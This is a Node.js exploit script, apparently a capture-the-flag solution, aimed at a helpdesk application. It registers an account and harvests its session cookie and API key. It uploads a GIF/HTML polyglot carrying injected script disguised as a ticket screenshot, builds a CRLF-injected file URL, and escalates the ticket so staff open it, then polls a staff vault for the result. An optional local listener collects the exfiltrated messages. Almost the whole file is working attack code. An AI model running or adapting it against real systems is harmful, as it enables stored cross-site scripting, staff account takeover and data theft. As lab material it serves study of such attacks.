const http = require('http');
const fs = require('fs');
const path = require('path');

const H = (process.argv[2] || process.env.HELPDESK || 'http://localhost:8080').replace(/\/+$/, '');
const LOG = process.env.LOG || '';
const user = 'u' + Math.random().toString(36).slice(2, 10);
const pass = 'pw-' + Math.random().toString(36).slice(2);
const jar = {};
const sleep = ms => new Promise(r => setTimeout(r, ms));

async function req(method, url, { body, headers = {} } = {}) {
  for (let tries = 0; tries < 5; tries++) {
    const cookie = Object.entries(jar).map(([k, v]) => `${k}=${v}`).join('; ');
    const r = await fetch(H + url, { method, body, redirect: 'manual', headers: { ...headers, ...(cookie && { cookie }) } });
    if (r.status === 429) {
      const wait = Math.min((tries + 1) * 3000, 15000);
      console.log(`[*] 429 on ${method} ${url}, waiting ${wait}ms`);
      await sleep(wait);
      continue;
    }
    for (const c of r.headers.getSetCookie()) {
      const [kv] = c.split(';');
      const i = kv.indexOf('=');
      jar[kv.slice(0, i)] = kv.slice(i + 1);
    }
    return { status: r.status, headers: r.headers, text: await r.text() };
  }
  throw new Error(`429 persisted after retries on ${method} ${url}`);
}

const csrfOf = html => { const m = html.match(/name="csrf-token" content="([a-f0-9]+)"/); return m ? m[1] : null; };
const form = o => ({ body: new URLSearchParams(o).toString(), headers: { 'content-type': 'application/x-www-form-urlencoded' } });

async function login() {
  let page = await req('GET', '/login');
  await req('POST', '/login', form({ _csrf: csrfOf(page.text), username: user, password: pass }));
  if (!jar.tessera_sid) throw new Error('login failed');
  return jar.tessera_sid;
}

function buildPolyglot(sid, api) {
  const js = fs.readFileSync(path.join(__dirname, 'exploit.js'), 'utf8')
    .replace('__SID__', sid).replace('__API__', api).replace('__USER__', user).replace('__LOG__', LOG);
  return Buffer.from(`GIF89a<script>${js}</script><!--${' '.repeat(4096)}-->`);
}

async function uploadPolyglot(poly) {
  let page = await req('GET', '/tickets/new');
  const csrf = csrfOf(page.text);
  if (!csrf) throw new Error('no CSRF on /tickets/new (status ' + page.status + ')');
  const fd = new FormData();
  fd.append('_csrf', csrf);
  fd.append('subject', 'Checkout page crashes');
  fd.append('body', 'Screenshot attached.');
  fd.append('attachment', new Blob([poly], { type: 'image/gif' }), 'screenshot.gif');
  const created = await req('POST', '/tickets', { body: fd });
  console.log(`[*] ticket POST status=${created.status}`);
  const loc = created.headers.get('location');
  if (!loc) {
    console.log('[*] no Location header; body preview:', created.text.slice(0, 200));
    throw new Error('ticket creation failed');
  }
  page = await req('GET', loc);
  const fid = page.text.match(/files\.tessera\.test\/([a-f0-9]{32})\//);
  if (!fid) throw new Error('no fid in ticket page');
  return { loc, fid: fid[1] };
}

async function main() {
  console.log(`[*] target ${H}`);

  let page = await req('GET', '/register');
  await req('POST', '/register', form({ _csrf: csrfOf(page.text), username: user, password: pass }));

  let sid = await login();
  page = await req('GET', '/settings');
  const api = page.text.match(/tsk_[a-f0-9]{40}/)[0];
  console.log(`[*] attacker ${user}  api ${api}  sid ${sid.slice(0, 20)}...`);

  let { loc, fid } = await uploadPolyglot(buildPolyglot(sid, api));
  let target = `http://files.tessera.test/${fid}/a%0d%0a%0d%0a.html`;
  console.log(`[*] foothold ${target}`);

  for (let attempt = 0; attempt < 10; attempt++) {
    page = await req('GET', loc);
    const csrf = csrfOf(page.text);
    if (!csrf) throw new Error('no CSRF on ticket page (status ' + page.status + ')');
    const esc = await req('POST', '/escalate', form({ _csrf: csrf, url: target }));
    const msg = (esc.text.match(/<p>([^<]*)<\/p>/)?.[1] || `HTTP ${esc.status}`).replace(/&amp;/g, '&');
    console.log(`[*] escalate: ${msg}`);
    if (!/already looking/.test(msg)) break;
    await sleep(15000);
  }

  let lastReport = '';
  for (let i = 0; i < 60; i++) {
    await sleep(2000);
    const v = await req('GET', '/staff/vault');
    if (v.status === 200) { console.log(`[+] ${v.text.trim().split('\n').pop()}`); return; }
    try {
      const me = await fetch(H + '/api/v1/me', { headers: { authorization: 'Bearer ' + api } }).then(r => r.json());
      const report = me.theme?.accent || '';
      if (report !== lastReport && report !== '#2a7ab0') {
        lastReport = report;
        console.log(`[exploit] ${report}`);
      }
    } catch {}
  }
  console.log('[-] not promoted');
}

if (LOG) {
  http.createServer((q, s) => {
    const m = new URL(q.url, 'http://x').searchParams.get('m');
    if (m) console.log('[exploit]', m);
    s.setHeader('access-control-allow-origin', '*');
    s.end();
  }).listen(9999);
}
main().then(() => process.exit(0), e => { console.error(e); process.exit(1); });
